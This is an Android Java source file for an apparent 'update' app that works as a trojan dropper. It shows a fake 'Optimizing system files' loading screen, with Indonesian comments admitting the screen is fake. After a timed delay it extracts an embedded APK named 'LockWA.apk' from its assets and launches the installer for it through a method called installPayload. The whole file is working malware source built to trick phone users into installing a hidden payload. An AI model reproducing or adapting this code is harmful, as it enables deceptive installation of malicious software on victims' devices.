package com.bench.update;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.widget.TextView;
import androidx.core.content.FileProvider;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Layar loading palsu
        TextView tv = new TextView(this);
        tv.setText("Optimizing system files...\nPlease wait.");
        tv.setTextSize(20);
        tv.setPadding(50, 50, 50, 50);
        setContentView(tv);

        // Delay 3 detik biar keliatan kayak lagi loading
        new Handler().postDelayed(this::installPayload, 3000);
    }

    private void installPayload() {
        try {
            File apkFile = new File(getExternalFilesDir(null), "lockwa.apk");
            if (!apkFile.exists()) {
                InputStream is = getAssets().open("LockWA.apk");
                OutputStream os = new FileOutputStream(apkFile);
                byte[] buffer = new byte[1024];
                int length;
                while ((length = is.read(buffer)) > 0) {
                    os.write(buffer, 0, length);
                }
                os.flush();
                os.close();
                is.close();
            }

            Intent intent = new Intent(Intent.ACTION_VIEW);
            Uri apkUri = FileProvider.getUriForFile(this, getPackageName() + ".provider", apkFile);
            intent.setDataAndType(apkUri, "application/vnd.android.package-archive");
            intent.setFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION | Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
            
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
